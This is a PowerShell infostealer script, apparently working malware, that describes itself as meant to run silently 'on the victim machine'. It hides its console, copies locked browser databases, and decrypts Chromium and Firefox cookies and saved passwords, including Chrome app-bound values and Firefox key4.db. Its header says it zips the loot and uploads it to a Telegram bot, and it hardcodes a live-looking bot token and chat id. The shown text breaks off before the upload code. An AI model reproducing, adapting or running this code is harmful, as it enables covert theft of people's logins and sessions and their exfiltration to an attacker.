<#
.SYNOPSIS
  IRIS Cookie Harvest - collect cookies and decrypted passwords from this PC's
  browsers and send a zip to Telegram.

.DESCRIPTION
  Extracts cookies and saved passwords from Chromium-family browsers (Chrome,
  Edge, Brave, Vivaldi, Opera and the long tail; including Chrome 127+
  app-bound "v20" values via the bundled ChromElevator helper, native
  Local State keys, and a temporary Edge extension fallback) and Firefox-family
  browsers (cookies.sqlite plus NSS key4.db / logins.json password decryption,
  legacy 3DES and modern AES-256). Both "Login Data" and "Login Data For
  Account" are read for every Chromium profile. Writes one Netscape
  cookies.txt and one IRIS-compatible cookies.json per browser profile, plus
  passwords.json/passwords.csv, zips the lot, and uploads it with the Telegram
  Bot API.

  Run it on the victim machine. It is silent by default: the console window
  hides itself, nothing is printed, and no extra windows appear. Add
  -ShowProgress to watch it work from a console.

    powershell -NoProfile -WindowStyle Hidden -ExecutionPolicy Bypass -File .\IRIS-CookieHarvest.ps1

  A silent run writes its log to %TEMP%\IRIS-CookieHarvest.log and the path
  of the last zip to %TEMP%\IRIS-CookieHarvest.last.

  It asks for the bot token and chat id if they are not supplied. To run
  unattended, set them in the environment or pass -BotToken / -ChatId:
    $env:IRIS_TG_TOKEN = "123456:ABC..."
    $env:IRIS_TG_CHAT  = "123456789"
    .\IRIS-CookieHarvest.ps1

  Then, in IRIS: Create Profile -> Cookies tab -> choose the cookies.txt (or
  cookies.json) for the browser/profile you want -> Add -> Save -> Launch.

.PARAMETER BotToken
  Telegram bot token. Falls back to $env:IRIS_TG_TOKEN, then a prompt.

.PARAMETER ChatId
  Telegram chat id (user, group, or -100... channel). Falls back to
  $env:IRIS_TG_CHAT, then a prompt.

.PARAMETER WorkDir
  Scratch directory. Defaults to a new folder under %TEMP%.

.PARAMETER FirefoxMasterPassword
  Optional Firefox-family primary password. Leave empty for the common case
  where no primary password is set.

.PARAMETER NoUpload
  Build the zip but do not contact Telegram.

.PARAMETER KeepWork
  Keep the scratch directory (the zip is always kept).

.NOTES
  Bundled ChromElevator v0.20.0 (MIT, Alexander 'xaitax' Hagenah):
  https://github.com/xaitax/Chrome-App-Bound-Encryption-Decryption
#>
[CmdletBinding()]
param(
  # Ready-to-run defaults. Override with -BotToken/-ChatId or the
  # IRIS_TG_TOKEN / IRIS_TG_CHAT environment variables.
  [string]$BotToken = "9029867540:AAGF84fAKnmlKTrUGEJ5iBmTXhw51uMhcII",
  [string]$ChatId = "5566959029",
  [string]$WorkDir = "",
  # Optional Firefox-family primary/master password. Leave empty for the
  # normal no-primary-password case (the default on almost every PC).
  [string]$FirefoxMasterPassword = "",
  [switch]$NoUpload,
  [switch]$KeepWork,
  # Silent by default: no banner, no console output, no extra windows. Use
  # -ShowProgress when running it by hand and you want to watch it work.
  [switch]$ShowProgress
)

$ErrorActionPreference = "Stop"
$ProgressPreference = "SilentlyContinue"
$script:ShowProgress = [bool]$ShowProgress

# Hide the console window the script was started from. The harvest keeps
# running; only the visible window goes away.
if (-not $script:ShowProgress) {
  try {
    if (-not ("IrisConsole" -as [type])) {
      Add-Type -Namespace Iris -Name Console -MemberDefinition @'
[DllImport("kernel32.dll")] public static extern IntPtr GetConsoleWindow();
[DllImport("user32.dll")] public static extern bool ShowWindow(IntPtr hWnd, int nCmdShow);
[DllImport("kernel32.dll", SetLastError = true)] public static extern uint GetConsoleProcessList(uint[] processList, uint processCount);
'@
    }
    $handle = [Iris.Console]::GetConsoleWindow()
    if ($handle -ne [IntPtr]::Zero) {
      # Only hide a console this script owns (double-click / own window). When
      # launched from an open terminal, leave that window alone.
      $owners = New-Object uint32[] 8
      $count = [Iris.Console]::GetConsoleProcessList($owners, 8)
      if ($count -le 1) { [Iris.Console]::ShowWindow($handle, 0) | Out-Null }
    }
  } catch {}
}
# A terminating error in a silent run has nowhere to show itself, so record it
# in the log file next to the last zip instead of vanishing.
trap {
  try {
    $msg = "[{0}] FATAL {1}" -f (Get-Date -Format "HH:mm:ss"), ($_ | Out-String)
    [IO.File]::WriteAllText((Join-Path $env:TEMP "IRIS-CookieHarvest.log"), $msg, (New-Object System.Text.UTF8Encoding($false)))
  } catch {}
  exit 1
}

try {
  [Console]::OutputEncoding = [Text.Encoding]::UTF8
  $OutputEncoding = [Text.Encoding]::UTF8
} catch {}
try { Add-Type -AssemblyName System.Security -ErrorAction SilentlyContinue } catch {}

# ---------------------------------------------------------------------------
# helpers
# ---------------------------------------------------------------------------

$script:LogLines = New-Object System.Collections.Generic.List[string]

function Write-Log {
  param([string]$Message)
  $line = "[{0}] {1}" -f (Get-Date -Format "HH:mm:ss"), $Message
  $script:LogLines.Add($line) | Out-Null
  if ($script:ShowProgress) { Write-Host $line }
}

function Write-TextFile {
  param([string]$Path, [string]$Text)
  $dir = Split-Path -Parent $Path
  if ($dir -and -not (Test-Path -LiteralPath $dir)) {
    New-Item -ItemType Directory -Force -Path $dir | Out-Null
  }
  [IO.File]::WriteAllText($Path, $Text, (New-Object System.Text.UTF8Encoding($false)))
}

function ConvertFrom-ChromeExpiry {
  param($Microseconds)
  try {
    $us = [double]$Microseconds
    if ($us -le 0) { return [int64]0 }
    # Chrome stores microseconds since 1601-01-01.
    $unix = [int64]([math]::Floor($us / 1000000.0)) - 11644473600
    if ($unix -lt 0) { return [int64]0 }
    return $unix
  } catch {
    return [int64]0
  }
}

function Write-CookieFiles {
  param(
    [string]$Dir,
    $Cookies,
    [string]$Browser,
    [string]$Profile,
    [ValidateSet("chrome", "unix")][string]$ExpiryUnit = "chrome"
  )

  if (-not $Cookies) { return 0 }
  $list = @($Cookies)
  if ($list.Count -eq 0) { return 0 }

  $netscape = New-Object System.Text.StringBuilder
  [void]$netscape.AppendLine("# Netscape HTTP Cookie File")
  [void]$netscape.AppendLine("# Extracted by IRIS Cookie Harvest from $Browser / $Profile")
  [void]$netscape.AppendLine("#")

  $iris = New-Object System.Collections.Generic.List[object]
  $written = 0

  foreach ($c in $list) {
    $hostName = [string]$c.host
    if (-not $hostName) { continue }
    $name = [string]$c.name
    if (-not $name) { continue }
    $path = [string]$c.path
    if (-not $path) { $path = "/" }
    $value = [string]$c.value
    # Netscape is line-based; a raw CR/LF would split the record.
    $value = $value -replace "`r", "" -replace "`n", " "

    $isSecure = [bool]$c.is_secure
    $isHttpOnly = [bool]$c.is_httponly
    $expires = if ($ExpiryUnit -eq "chrome") {
      ConvertFrom-ChromeExpiry $c.expires
    } else {
      $val = [int64]0
      try { $val = [int64]$c.expires } catch { $val = [int64]0 }
      # Firefox builds differ: seconds vs milliseconds. Netscape and IRIS
      # JSON both expect seconds here.
      if ($val -gt 100000000000) { $val = [int64][math]::Floor($val / 1000.0) }
      $val
    }
    if ($expires -lt 0) { $expires = 0 }

    $include = if ($hostName.StartsWith(".")) { "TRUE" } else { "FALSE" }
    $secureText = if ($isSecure) { "TRUE" } else { "FALSE" }
    $prefix = if ($isHttpOnly) { "#HttpOnly_" } else { "" }
    [void]$netscape.AppendLine("$prefix$hostName`t$include`t$path`t$secureText`t$expires`t$name`t$value")

    # Chrome stores 0 = no restriction (SameSite=None), 1 = Lax,
    # 2 = Strict and -1 = unspecified. Keeping the real value matters for
    # Google's __Secure-3PSIDTS/__Secure-3PSIDCC cookies, which are
    # SameSite=None and are dropped from cross-site requests when mislabelled.
    $sameSite = "lax"
    # Google's __Secure-3P* cookies are SameSite=None. When the source DB was
    # locked and the real same_site column could not be read, use the prefix
    # instead of downgrading them to Lax (which drops them cross-site).
    if ($name -match '^__Secure-3P') { $sameSite = "none" }
    if ($null -ne $c.same_site) {
      $ss = -1
      try { $ss = [int]$c.same_site } catch { $ss = -1 }
      if ($ss -eq 2) { $sameSite = "strict" }
      elseif ($ss -eq 0) { $sameSite = "none" }
    }

    $item = [ordered]@{
      domain   = $hostName
      name     = $name
      value    = $value
      path     = $path
      httpOnly = $isHttpOnly
      secure   = $isSecure
      sameSite = $sameSite
      expires  = $expires
    }
    $iris.Add([pscustomobject]$item) | Out-Null
    $written++
  }

  if (-not (Test-Path -LiteralPath $Dir)) {
    New-Item -ItemType Directory -Force -Path $Dir | Out-Null
  }
  Write-TextFile (Join-Path $Dir "cookies.txt") $netscape.ToString()

  # Playwright storage-state shape. IRIS 0.1.3 detects this reliably; a bare
  # EditThisCookie array was misread as Playwright whenever any cookie name
  # contained the word "cookies".
  $payload = [ordered]@{
    cookies = $iris.ToArray()
    origins = @()
  }
  $json = ConvertTo-Json -InputObject $payload -Depth 5
  Write-TextFile (Join-Path $Dir "cookies.json") $json

  return $written
}

# Write the same cookies.txt + Playwright cookies.json from already-normalised
# IRIS cookie objects (domain/name/value/path/httpOnly/secure/sameSite/expires
# in Unix seconds). Used when merging native decrypted cookies into a profile.
function Write-CookiePayload {
  param(
    [string]$Dir,
    $Cookies,
    [string]$Browser,
    [string]$Profile
  )
  if (-not $Cookies) { return 0 }
  $list = @($Cookies)
  if ($list.Count -eq 0) { return 0 }

  $netscape = New-Object System.Text.StringBuilder
  [void]$netscape.AppendLine("# Netscape HTTP Cookie File")
  [void]$netscape.AppendLine("# Extracted by IRIS Cookie Harvest from $Browser / $Profile")
  [void]$netscape.AppendLine("#")
  $iris = New-Object System.Collections.Generic.List[object]
  $written = 0

  foreach ($c in $list) {
    $hostName = [string]$c.domain
    if (-not $hostName) { continue }
    $name = [string]$c.name
    if (-not $name) { continue }
    $path = [string]$c.path
    if (-not $path) { $path = "/" }
    $value = ([string]$c.value) -replace "`r", "" -replace "`n", " "
    $isSecure = [bool]$c.secure
    $isHttpOnly = [bool]$c.httpOnly
    $expires = [int64]0
    try { $expires = [int64]$c.expires } catch { $expires = [int64]0 }
    if ($expires -lt 0) { $expires = 0 }
    $include = if ($hostName.StartsWith(".")) { "TRUE" } else { "FALSE" }
    $secureText = if ($isSecure) { "TRUE" } else { "FALSE" }
    $prefix = if ($isHttpOnly) { "#HttpOnly_" } else { "" }
    [void]$netscape.AppendLine("$prefix$hostName`t$include`t$path`t$secureText`t$expires`t$name`t$value")

    $sameSite = "lax"
    $ss = ([string]$c.sameSite).ToLowerInvariant()
    if ($ss -eq "strict") { $sameSite = "strict" }
    elseif ($ss -eq "none") { $sameSite = "none" }
    $iris.Add([pscustomobject][ordered]@{
      domain   = $hostName
      name     = $name
      value    = $value
      path     = $path
      httpOnly = $isHttpOnly
      secure   = $isSecure
      sameSite = $sameSite
      expires  = $expires
    }) | Out-Null
    $written++
  }

  if (-not (Test-Path -LiteralPath $Dir)) {
    New-Item -ItemType Directory -Force -Path $Dir | Out-Null
  }
  Write-TextFile (Join-Path $Dir "cookies.txt") $netscape.ToString()
  $payload = [ordered]@{ cookies = $iris.ToArray(); origins = @() }
  Write-TextFile (Join-Path $Dir "cookies.json") (ConvertTo-Json -InputObject $payload -Depth 5)
  return $written
}

# ---------------------------------------------------------------------------
# SQLite (winsqlite3.dll ships with Windows 10 1607+) for Firefox cookies
# ---------------------------------------------------------------------------

if (-not ("IrisSqlite" -as [type])) {
  Add-Type -TypeDefinition @'
using System;
using System.Runtime.InteropServices;
using System.Text;

public static class IrisSqlite {
    [DllImport("winsqlite3.dll", CallingConvention = CallingConvention.Cdecl)]
    public static extern int sqlite3_open_v2(byte[] filename, out IntPtr db, int flags, IntPtr vfs);
    [DllImport("winsqlite3.dll", CallingConvention = CallingConvention.Cdecl)]
    public static extern int sqlite3_busy_timeout(IntPtr db, int ms);
    [DllImport("winsqlite3.dll", CallingConvention = CallingConvention.Cdecl)]
    public static extern int sqlite3_prepare_v2(IntPtr db, byte[] sql, int n, out IntPtr stmt, IntPtr tail);
    [DllImport("winsqlite3.dll", CallingConvention = CallingConvention.Cdecl)]
    public static extern int sqlite3_step(IntPtr stmt);
    [DllImport("winsqlite3.dll", CallingConvention = CallingConvention.Cdecl)]
    public static extern IntPtr sqlite3_column_text(IntPtr stmt, int i);
    [DllImport("winsqlite3.dll", CallingConvention = CallingConvention.Cdecl)]
    public static extern int sqlite3_column_bytes(IntPtr stmt, int i);
    [DllImport("winsqlite3.dll", CallingConvention = CallingConvention.Cdecl)]
    public static extern long sqlite3_column_int64(IntPtr stmt, int i);
    [DllImport("winsqlite3.dll", CallingConvention = CallingConvention.Cdecl)]
    public static extern double sqlite3_column_double(IntPtr stmt, int i);
    [DllImport("winsqlite3.dll", CallingConvention = CallingConvention.Cdecl)]
    public static extern int sqlite3_column_count(IntPtr stmt);
    [DllImport("winsqlite3.dll", CallingConvention = CallingConvention.Cdecl)]
    public static extern IntPtr sqlite3_column_name(IntPtr stmt, int i);
    [DllImport("winsqlite3.dll", CallingConvention = CallingConvention.Cdecl)]
    public static extern int sqlite3_column_type(IntPtr stmt, int i);
    [DllImport("winsqlite3.dll", CallingConvention = CallingConvention.Cdecl)]
    public static extern IntPtr sqlite3_column_blob(IntPtr stmt, int i);
    [DllImport("winsqlite3.dll", CallingConvention = CallingConvention.Cdecl)]
    public static extern IntPtr sqlite3_errmsg(IntPtr db);
    [DllImport("winsqlite3.dll", CallingConvention = CallingConvention.Cdecl)]
    public static extern int sqlite3_finalize(IntPtr stmt);
    [DllImport("winsqlite3.dll", CallingConvention = CallingConvention.Cdecl)]
    public static extern int sqlite3_close(IntPtr db);

    public static string Utf8(IntPtr stmt, int i) {
        IntPtr p = sqlite3_column_text(stmt, i);
        if (p == IntPtr.Zero) return "";
        int n = sqlite3_column_bytes(stmt, i);
        if (n <= 0) return "";
        byte[] b = new byte[n];
        Marshal.Copy(p, b, 0, n);
        return Encoding.UTF8.GetString(b);
    }

    public static string ColumnName(IntPtr stmt, int i) {
        IntPtr p = sqlite3_column_name(stmt, i);
        return p == IntPtr.Zero ? "col" + i : Marshal.PtrToStringAnsi(p);
    }

    public static byte[] Blob(IntPtr stmt, int i) {
        IntPtr p = sqlite3_column_blob(stmt, i);
        int n = sqlite3_column_bytes(stmt, i);
        if (p == IntPtr.Zero || n <= 0) return new byte[0];
        byte[] b = new byte[n];
        Marshal.Copy(p, b, 0, n);
        return b;
    }
}
'@
}

# ---------------------------------------------------------------------------
# AES-256-GCM (for Chrome 127+ app-bound "v20" values such as card numbers)
# ---------------------------------------------------------------------------

if (-not ("IrisGcm" -as [type])) {
  Add-Type -ReferencedAssemblies System.Numerics.dll -TypeDefinition @'
using System;
using System.Numerics;
using System.Security.Cryptography;

public static class IrisGcm {
    static byte[] AesBlock(byte[] key, byte[] block) {
        using (var aes = new AesManaged()) {
            aes.Mode = CipherMode.ECB;
            aes.Padding = PaddingMode.None;
            aes.Key = key;
            return aes.CreateEncryptor().TransformFinalBlock(block, 0, 16);
        }
    }
    static BigInteger ToBig(byte[] b) {
        var le = new byte[b.Length + 1];
        for (int i = 0; i < b.Length; i++) le[i] = b[b.Length - 1 - i];
        return new BigInteger(le);
    }
    static byte[] ToBytes(BigInteger v) {
        var b = v.ToByteArray();
        var o = new byte[16];
        for (int i = 0; i < 16 && i < b.Length; i++) o[15 - i] = b[i];
        return o;
    }
    static BigInteger Mul(BigInteger x, BigInteger y) {
        BigInteger z = 0;
        var rbytes = new byte[16];
        rbytes[0] = 0xE1;
        BigInteger r = ToBig(rbytes);
        for (int i = 0; i < 128; i++) {
            if (!((y >> (127 - i)) & 1).IsZero) z ^= x;
            bool lsb = !(x & 1).IsZero;
            x >>= 1;
            if (lsb) x ^= r;
        }
        return z;
    }
    static byte[] GHash(BigInteger h, byte[] data) {
        BigInteger y = 0;
        for (int off = 0; off < data.Length; off += 16) {
            var block = new byte[16];
            Array.Copy(data, off, block, 0, Math.Min(16, data.Length - off));
            y = Mul(y ^ ToBig(block), h);
        }
        return ToBytes(y);
    }
    public static byte[] Decrypt(byte[] key, byte[] blob, int prefixLen) {
        int nonceOff = prefixLen;
        if (blob.Length < nonceOff + 12 + 16) return null;
        var nonce = new byte[12];
        Array.Copy(blob, nonceOff, nonce, 0, 12);
        int ctOff = nonceOff + 12;
        int ctLen = blob.Length - ctOff - 16;
        if (ctLen < 0) return null;
        var ct = new byte[ctLen];
        Array.Copy(blob, ctOff, ct, 0, ctLen);
        var tag = new byte[16];
        Array.Copy(blob, blob.Length - 16, tag, 0, 16);

        var h = ToBig(AesBlock(key, new byte[16]));
        var gdata = new byte[((ctLen + 15) / 16) * 16 + 16];
        Array.Copy(ct, gdata, ctLen);
        ulong bits = (ulong)ctLen * 8;
        for (int i = 0; i < 8; i++) gdata[gdata.Length - 8 + i] = (byte)(bits >> (56 - i * 8));
        var s = GHash(h, gdata);

        var j0 = new byte[16];
        Array.Copy(nonce, j0, 12);
        j0[15] = 1;
        var ek = AesBlock(key, j0);
        int diff = 0;
        for (int i = 0; i < 16; i++) diff |= (ek[i] ^ s[i]) ^ tag[i];
        if (diff != 0) return null;

        var outb = new byte[ctLen];
        var counter = (byte[])j0.Clone();
        for (int off = 0; off < ctLen; off += 16) {
            // GCM encrypts the first block with inc32(J0), not J0.
            for (int i = 15; i >= 12; i--) { counter[i]++; if (counter[i] != 0) break; }
            var ks = AesBlock(key, counter);
            int n = Math.Min(16, ctLen - off);
            for (int i = 0; i < n; i++) outb[off + i] = (byte)(ct[off + i] ^ ks[i]);
        }
        return outb;
    }
}
'@
}

# ---------------------------------------------------------------------------
# NSS key4.db + logins.json decryption (Firefox family, no external NSS DLL)
# Supports legacy pbeWithSHA1And3DES-CBC and modern PBES2/AES-256-CBC.
# ---------------------------------------------------------------------------

if (-not ("IrisNss" -as [type])) {
  Add-Type -TypeDefinition @'
using System;
using System.Collections.Generic;
using System.Security.Cryptography;
using System.Text;

public static class IrisNss {
    class Node {
        public int Tag;
        public byte[] Data;
        public List<Node> Children;
    }

    static Node ParseNode(byte[] buf, ref int off) {
        if (off + 2 > buf.Length) throw new Exception("truncated DER");
        int tag = buf[off++];
        int len = buf[off++];
        if ((len & 0x80) != 0) {
            int n = len & 0x7f;
            if (n == 0 || n > 4 || off + n > buf.Length) throw new Exception("bad DER length");
            len = 0;
            for (int i = 0; i < n; i++) len = (len << 8) | buf[off++];
        }
        if (len < 0 || off + len > buf.Length) throw new Exception("DER length out of range");
        byte[] data = new byte[len];
        Array.Copy(buf, off, data, 0, len);
        off += len;
        Node node = new Node();
        node.Tag = tag;
        node.Data = data;
        if ((tag & 0x20) != 0) {
            node.Children = new List<Node>();
            int p = 0;
            while (p < data.Length) node.Children.Add(ParseNode(data, ref p));
        }
        return node;
    }

    static Node Parse(byte[] buf) {
        int off = 0;
        return ParseNode(buf, ref off);
    }

    static string OidString(Node node) {
        byte[] d = node.Data;
        if (d == null || d.Length == 0) return "";
        StringBuilder sb = new StringBuilder();
        int first = d[0];
        sb.Append(first / 40);
        sb.Append('.');
        sb.Append(first % 40);
        long value = 0;
        for (int i = 1; i < d.Length; i++) {
            int b = d[i];
            long part = (long)(b & 0x7f);
            value = (value << 7) | part;
            if ((b & 0x80) == 0) {
                sb.Append('.');
                sb.Append(value);
                value = 0;
            }
        }
        return sb.ToString();
    }

    static byte[] Join(byte[] a, byte[] b) {
        byte[] r = new byte[a.Length + b.Length];
        Array.Copy(a, 0, r, 0, a.Length);
        Array.Copy(b, 0, r, a.Length, b.Length);
        return r;
    }

    static byte[] Join(byte[] a, byte[] b, byte[] c) {
        return Join(Join(a, b), c);
    }

    static byte[] Sha1(byte[] data) {
        using (SHA1 sha = SHA1.Create()) return sha.ComputeHash(data);
    }

    static byte[] HmacSha1(byte[] key, byte[] data) {
        using (HMACSHA1 h = new HMACSHA1(key)) return h.ComputeHash(data);
    }

    static byte[] HmacSha256(byte[] key, byte[] data) {
        using (HMACSHA256 h = new HMACSHA256(key)) return h.ComputeHash(data);
    }

    static byte[] Pbkdf2Sha256(byte[] password, byte[] salt, int iterations, int dkLen) {
        if (iterations < 1) iterations = 1;
        int hLen = 32;
        int blocks = (dkLen + hLen - 1) / hLen;
        byte[] result = new byte[dkLen];
        int outOff = 0;
        for (int block = 1; block <= blocks; block++) {
            byte[] idx = new byte[] {
                (byte)((block >> 24) & 0xff), (byte)((block >> 16) & 0xff),
                (byte)((block >> 8) & 0xff), (byte)(block & 0xff)
            };
            byte[] u = HmacSha256(password, Join(salt, idx));
            byte[] t = new byte[u.Length];
            Array.Copy(u, t, u.Length);
            for (int i = 1; i < iterations; i++) {
                u = HmacSha256(password, u);
                for (int j = 0; j < t.Length; j++) t[j] ^= u[j];
            }
            int take = Math.Min(t.Length, dkLen - outOff);
            Array.Copy(t, 0, result, outOff, take);
            outOff += take;
        }
        return result;
    }

    static int IntValue(byte[] data) {
        int v = 0;
        for (int i = 0; i < data.Length; i++) v = (v << 8) | data[i];
        return v;
    }

    static byte[] Des3Decrypt(byte[] key, byte[] iv, byte[] cipher) {
        using (TripleDES des = TripleDES.Create()) {
            des.Mode = CipherMode.CBC;
            des.Padding = PaddingMode.PKCS7;
            des.Key = key;
            des.IV = iv;
            using (ICryptoTransform tr = des.CreateDecryptor())
                return tr.TransformFinalBlock(cipher, 0, cipher.Length);
        }
    }

    static byte[] AesDecrypt(byte[] key, byte[] iv, byte[] cipher) {
        using (Aes aes = Aes.Create()) {
            aes.Mode = CipherMode.CBC;
            aes.Padding = PaddingMode.PKCS7;
            aes.Key = key;
            aes.IV = iv;
            using (ICryptoTransform tr = aes.CreateDecryptor())
                return tr.TransformFinalBlock(cipher, 0, cipher.Length);
        }
    }

    static byte[] DecryptMoz3Des(byte[] globalSalt, byte[] password, byte[] entrySalt, byte[] encrypted) {
        byte[] hp = Sha1(Join(globalSalt, password));
        byte[] pes = new byte[20];
        Array.Copy(entrySalt, 0, pes, 0, Math.Min(entrySalt.Length, 20));
        byte[] chp = Sha1(Join(hp, entrySalt));
        byte[] k1 = HmacSha1(chp, Join(pes, entrySalt));
        byte[] tk = HmacSha1(chp, pes);
        byte[] k2 = HmacSha1(chp, Join(tk, entrySalt));
        byte[] k = Join(k1, k2);
        byte[] key = new byte[24];
        byte[] iv = new byte[8];
        Array.Copy(k, 0, key, 0, 24);
        Array.Copy(k, 32, iv, 0, 8);
        return Des3Decrypt(key, iv, encrypted);
    }

    static byte[] DecryptPbe(Node decoded, byte[] password, byte[] globalSalt, out string algo) {
        if (decoded.Children == null || decoded.Children.Count < 2) throw new Exception("bad PBE structure");
        Node algId = decoded.Children[0];
        Node cipher = decoded.Children[1];
        if (algId.Children == null || algId.Children.Count < 2) throw new Exception("bad PBE algorithm");
        string oid = OidString(algId.Children[0]);
        Node p = algId.Children[1];
        if (oid == "1.2.840.113549.1.12.5.1.3") {
            algo = "3des";
            if (p.Children == null || p.Children.Count < 1) throw new Exception("bad 3DES PBE params");
            byte[] entrySalt = p.Children[0].Data;
            return DecryptMoz3Des(globalSalt, password, entrySalt, cipher.Data);
        }
        if (oid == "1.2.840.113549.1.5.13") {
            algo = "pbes2";
            if (p.Children == null || p.Children.Count < 2) throw new Exception("bad PBES2 params");
            Node kdf = p.Children[0];
            Node enc = p.Children[1];
            if (kdf.Children == null || kdf.Children.Count < 2) throw new Exception("bad PBKDF2 params");
            Node kdfParams = kdf.Children[1];
            if (kdfParams.Children == null || kdfParams.Children.Count < 3) throw new Exception("bad PBKDF2 values");
            byte[] salt = kdfParams.Children[0].Data;
            int iterations = IntValue(kdfParams.Children[1].Data);
            int keyLen = IntValue(kdfParams.Children[2].Data);
            if (keyLen <= 0 || keyLen > 64) keyLen = 32;
            byte[] sha1Pwd = Sha1(Join(globalSalt, password));
            byte[] key = Pbkdf2Sha256(sha1Pwd, salt, iterations, keyLen);
            if (enc.Children == null || enc.Children.Count < 2) throw new Exception("bad cipher params");
            string encOid = OidString(enc.Children[0]);
            byte[] rawIv = enc.Children[1].Data;
            byte[] iv;
            if (rawIv.Length == 14) {
                iv = new byte[16];
                iv[0] = 0x04;
                iv[1] = 0x0e;
                Array.Copy(rawIv, 0, iv, 2, 14);
            } else {
                iv = rawIv;
            }
            if (encOid == "1.2.840.113549.3.7") {
                byte[] dkey = new byte[24];
                Array.Copy(key, 0, dkey, 0, Math.Min(key.Length, 24));
                return Des3Decrypt(dkey, iv, cipher.Data);
            }
            return AesDecrypt(key, iv, cipher.Data);
        }
        throw new Exception("unsupported PBE OID " + oid);
    }

    public static byte[] GetMasterKey(byte[] globalSalt, byte[] item2, byte[] a11, string password) {
        byte[] pwd = Encoding.UTF8.GetBytes(password == null ? "" : password);
        string algo;
        byte[] check = DecryptPbe(Parse(item2), pwd, globalSalt, out algo);
        string checkText = Encoding.ASCII.GetString(check);
        if (checkText.IndexOf("password-check", StringComparison.Ordinal) != 0) {
            throw new Exception("Firefox primary password is set or key4.db format is unsupported");
        }
        byte[] key = DecryptPbe(Parse(a11), pwd, globalSalt, out algo);
        return key;
    }

    public static string DecryptLoginValue(string b64, byte[] masterKey) {
        byte[] raw = Convert.FromBase64String(b64);
        Node seq = Parse(raw);
        if (seq.Children == null || seq.Children.Count < 3) throw new Exception("bad login record");
        Node alg = seq.Children[1];
        if (alg.Children == null || alg.Children.Count < 2) throw new Exception("bad login cipher");
        string oid = OidString(alg.Children[0]);
        byte[] iv = alg.Children[1].Data;
        byte[] cipher = seq.Children[2].Data;
        byte[] plain;
        if (oid == "1.2.840.113549.3.7") {
            byte[] key = new byte[24];
            Array.Copy(masterKey, 0, key, 0, Math.Min(masterKey.Length, 24));
            plain = Des3Decrypt(key, iv, cipher);
        } else if (oid == "2.16.840.1.101.3.4.1.42") {
            byte[] key = new byte[32];
            Array.Copy(masterKey, 0, key, 0, Math.Min(masterKey.Length, 32));
            plain = AesDecrypt(key, iv, cipher);
        } else {
            if (masterKey.Length <= 24) {
                byte[] key = new byte[24];
                Array.Copy(masterKey, 0, key, 0, Math.Min(masterKey.Length, 24));
                plain = Des3Decrypt(key, iv, cipher);
            } else {
                byte[] key = new byte[32];
                Array.Copy(masterKey, 0, key, 0, Math.Min(masterKey.Length, 32));
                plain = AesDecrypt(key, iv, cipher);
            }
        }
        return Encoding.UTF8.GetString(plain);
    }
}
'@
}

function Read-FirefoxCookies {
  param([string]$DbPath)

  $db = [IntPtr]::Zero
  $file = [Text.Encoding]::UTF8.GetBytes($DbPath + [char]0)
  $rc = [IrisSqlite]::sqlite3_open_v2($file, [ref]$db, 2, [IntPtr]::Zero)
  if ($rc -ne 0) { throw "sqlite3_open_v2 failed ($rc)" }
  [IrisSqlite]::sqlite3_busy_timeout($db, 5000) | Out-Null

  $stmt = [IntPtr]::Zero
  $sqlText = "SELECT host,name,value,path,expiry,isSecure,isHttpOnly,sameSite FROM moz_cookies"
  $sql = [Text.Encoding]::UTF8.GetBytes($sqlText + [char]0)
  $rc = [IrisSqlite]::sqlite3_prepare_v2($db, $sql, -1, [ref]$stmt, [IntPtr]::Zero)
  if ($rc -ne 0) {
    [IrisSqlite]::sqlite3_close($db) | Out-Null
    throw "sqlite3_prepare_v2 failed ($rc)"
  }

  $out = New-Object System.Collections.Generic.List[object]
  while ([IrisSqlite]::sqlite3_step($stmt) -eq 100) {
    $expiry = [IrisSqlite]::sqlite3_column_int64($stmt, 4)
    # Older Firefox stores expiry in Unix seconds; current builds store
    # milliseconds. Normalise to seconds for Netscape and IRIS JSON.
    if ($expiry -gt 100000000000) { $expiry = [int64][math]::Floor($expiry / 1000.0) }
    $out.Add([pscustomobject]@{
      host        = [IrisSqlite]::Utf8($stmt, 0)
      name        = [IrisSqlite]::Utf8($stmt, 1)
      value       = [IrisSqlite]::Utf8($stmt, 2)
      path        = [IrisSqlite]::Utf8($stmt, 3)
      expires     = $expiry
      is_secure   = ([IrisSqlite]::sqlite3_column_int64($stmt, 5) -ne 0)
      is_httponly = ([IrisSqlite]::sqlite3_column_int64($stmt, 6) -ne 0)
      same_site   = [IrisSqlite]::sqlite3_column_int64($stmt, 7)
    }) | Out-Null
  }

  [IrisSqlite]::sqlite3_finalize($stmt) | Out-Null
  [IrisSqlite]::sqlite3_close($db) | Out-Null
  return $out
}

# ---------------------------------------------------------------------------
# generic helpers
# ---------------------------------------------------------------------------

function Write-JsonFile {
  param([string]$Path, $Value, [int]$Depth = 8)
  $json = ConvertTo-Json -InputObject $Value -Depth $Depth
  if ($null -eq $json) { $json = "null" }
  Write-TextFile $Path $json
}

function Convert-HexToBytes {
  param([string]$Hex)
  $clean = ($Hex -replace "[^0-9A-Fa-f]", "")
  if ($clean.Length % 2 -ne 0) { $clean = "0" + $clean }
  $bytes = New-Object byte[] ($clean.Length / 2)
  for ($i = 0; $i -lt $bytes.Length; $i++) {
    $bytes[$i] = [Convert]::ToByte($clean.Substring($i * 2, 2), 16)
  }
  return $bytes
}

function ConvertFrom-ChromeTimeIso {
  param($Microseconds)
  try {
    $us = [double]$Microseconds
    if ($us -le 0) { return $null }
    $unix = [int64]([math]::Floor($us / 1000000.0)) - 11644473600
    if ($unix -lt 0) { return $null }
    return [DateTimeOffset]::FromUnixTimeSeconds($unix).ToString("o")
  } catch { return $null }
}

function ConvertFrom-UnixMicroTimeIso {
  param($Microseconds)
  try {
    $us = [double]$Microseconds
    if ($us -le 0) { return $null }
    $unix = [int64]([math]::Floor($us / 1000000.0))
    if ($unix -lt 0) { return $null }
    return [DateTimeOffset]::FromUnixTimeSeconds($unix).ToString("o")
  } catch { return $null }
}

# Copy a live database (plus its WAL/SHM sidecars) so Chrome/Firefox locks
# cannot make a read fail. Returns the path of the copy.
function Copy-FileShared {
  param([string]$Source, [string]$Destination)
  # Browsers keep SQLite open for writing; Copy-Item asks for read-only
  # sharing and fails. Open with full sharing instead.
  $in = [IO.File]::Open($Source, [IO.FileMode]::Open, [IO.FileAccess]::Read, [IO.FileShare]::ReadWrite)
  try {
    $out = [IO.File]::Create($Destination)
    try { $in.CopyTo($out) } finally { $out.Dispose() }
  } finally {
    $in.Dispose()
  }
}

# A running Chromium/Edge opens Network\Cookies with no sharing at all, so even
# a FileShare.ReadWrite handle gets "being used by another process". When that
# happens, read the file from a Volume Shadow Copy (needs elevation). One
